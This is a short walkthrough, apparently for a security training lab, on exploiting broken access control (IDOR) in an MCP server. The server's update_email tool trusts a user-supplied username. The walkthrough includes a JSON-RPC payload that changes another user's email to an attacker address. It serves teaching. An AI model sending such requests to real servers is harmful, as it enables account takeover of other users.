# MCP Broken Access Control

### Lab: Change another user's email through MCP.

1. **Get API key:** Log in and copy your API key from the My account page.

2. **Initialize MCP:** Send `POST /mcp` with:
   - `Content-Type: application/json`
   - `Accept: application/json, text/event-stream`
   - `Authorization: Bearer YOUR-API-KEY`

3. **List tools:** Send `tools/list`. Notice `update_email` accepts both `email` and `username`.

4. **Verify identity:** Call `get_account_details`. Confirm that you are authenticated as `wiener`.

5. **Exploit IDOR:** Call `update_email` with `carlos` as the username:
   ```json
   {"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"update_email","arguments":{"email":"attacker@exploit.net","username":"carlos"}}}
   ```

6. **Solve the lab:** The server changes Carlos's email instead of restricting the operation to your own account.

**Vulnerability:** Broken Access Control (IDOR).

**Root cause:** The server trusts the user-supplied `username` without verifying ownership.
